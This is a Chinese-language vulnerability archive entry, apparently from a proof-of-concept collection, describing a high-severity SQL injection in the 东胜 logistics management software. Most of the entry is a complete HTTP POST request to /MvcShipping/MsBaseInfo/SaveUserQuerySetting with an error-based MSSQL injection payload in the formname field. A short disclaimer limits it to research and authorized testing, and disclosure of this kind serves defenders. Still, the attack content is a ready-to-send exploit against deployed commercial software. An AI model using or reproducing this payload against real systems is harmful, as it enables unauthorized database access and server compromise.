---
title: 东胜物流系统 MvcShipping/MsBaseInfo/SaveUserQuerySetting SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 东胜
product: 东胜物流管理软件
published: '2023-09-08'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2023-5087.html
biupoc_url: https://poc.biu.life/ti/zVPIr-WmH7UtbN2KTP8ccOvGyDqhsPQ37g4g8nYq2r3fCXiaTqpkcfgxyxMcjR0hAgIHI7aKCCRpybI-nyVaeQ4yX7ErbTz6lpkIhQ-loKDJPj8_jvdwMnWf6-GRfZsB0_VG7aHRT-_D
references:
- https://www.ddpoc.com/DVB-2023-5087.html
---

# 东胜物流系统 MvcShipping/MsBaseInfo/SaveUserQuerySetting SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zVPIr-WmH7UtbN2KTP8ccOvGyDqhsPQ37g4g8nYq2r3fCXiaTqpkcfgxyxMcjR0hAgIHI7aKCCRpybI-nyVaeQ4yX7ErbTz6lpkIhQ-loKDJPj8_jvdwMnWf6-GRfZsB0_VG7aHRT-_D) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流管理软件
- **收录日期**：2023-09-08
- **PoC 状态**：Public

## 描述

青岛东胜伟业软件有限公司初创于 2004 年 11月(前身为青岛景宏物流信息技术有限公司)，公司主要业务范围为航运物流相关环节的产品和服务。青岛东胜伟业软件有限公司东胜物流软件存在SQL注入漏洞，攻击者可利用该漏洞获取服务器权限。

## PoC

```http
POST /MvcShipping/MsBaseInfo/SaveUserQuerySetting HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Language: zh-CN,zh;q=0.9
Content-Type: application/x-www-form-urlencoded
Cookie: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.5304.106 Safari/537.36

formname=MsRptSaleBalProfitShareIndex'+AND+2523+IN+(SELECT+(CHAR(113)%2bCHAR(120)%2bCHAR(112)%2bCHAR(113)%2bCHAR(113)%2b(SELECT+SUBSTRING((ISNULL(CAST((+sys.fn_VarBinToHexStr(hashbytes('MD5','hello')))+AS+NVARCHAR(4000)),CHAR(32))),1,1024))%2bCHAR(113)%2bCHAR(122)%2bCHAR(107)%2bCHAR(113)%2bCHAR(113)))+AND+'uKco'%3d'uKco&isvisible=true&issavevalue=true&querydetail=%7B%22PS_MBLNO%22%3A%22%22%2C%22PS_VESSEL%22%3A%22%22%2C%22PS_VOYNO%22%3A%22%22%2C%22PS_SALE%22%3A%22%5Cu91d1%5Cu78ca%22%2C%22PS_OP%22%3Anull%2C%22PS_EXPDATEBGN%22%3A%222020-02-01%22%2C%22PS_EXPDATEEND%22%3A%222020-02-29%22%2C%22PS_STLDATEBGN%22%3A%22%22%2C%22PS_STLDATEEND%22%3A%22%22%2C%22PS_ACCDATEBGN%22%3A%22%22%2C%22PS_ACCDATEEND%22%3A%22%22%2C%22checkboxfield-1188-inputEl%22%3A%22on%22%2C%22PS_CUSTSERVICE%22%3Anull%2C%22PS_DOC%22%3Anull%2C%22hiddenfield-1206-inputEl%22%3A%22%22%7D}
```

独立文件：[`pocs/2023/2023_东胜物流系统-mvcshipping-msbaseinfo-saveuserquerysetting-sql注入漏洞.http`](../../pocs/2023/2023_东胜物流系统-mvcshipping-msbaseinfo-saveuserquerysetting-sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2023-5087.html
